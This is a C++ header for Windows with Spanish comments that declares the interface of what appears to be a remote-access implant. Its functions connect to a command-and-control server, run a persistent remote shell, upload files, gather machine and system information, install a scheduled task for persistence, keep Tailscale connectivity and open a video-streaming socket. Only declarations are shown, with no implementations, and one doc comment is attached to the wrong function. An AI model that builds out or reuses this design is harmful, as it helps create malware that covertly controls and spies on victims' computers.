#ifndef UTILS_H
#define UTILS_H

#include <string>
#include <winsock2.h>

namespace Utils {
    // --- GESTIÓN DE RED (SOCKETS) ---
    void ConnectC2();
    std::string ReceiveTask();
    void SendShellReport(const std::string& output);
    void UploadFile(const std::string& filePath);

    // --- SHELL PERSISTENTE ---
    void InitPersistentShell();
    std::string InteractWithShell(const std::string& input);

    // --- UTILIDADES DE SISTEMA ---
    std::string GetMachineID();
    std::string GetSysInfo(); // Nueva función
    std::string GetDateTimeString();
    void WriteLog(const std::string& text);
    void WriteDebug(const std::string& text); // Añadido para diagnóstico
    std::string GetFullLogPath(const std::string& fileName);
    void InstallTask();
    /**
     * Crea un socket secundario dedicado para el flujo de video.
     * @param port El puerto donde escucha el servidor de video (ej. "4445").
     * @return Un SOCKET válido o INVALID_SOCKET si falla.
     */
    void EnsureTailscaleConnectivity();
    SOCKET ConnectVideoSocket(const std::string& port);
}

#endif
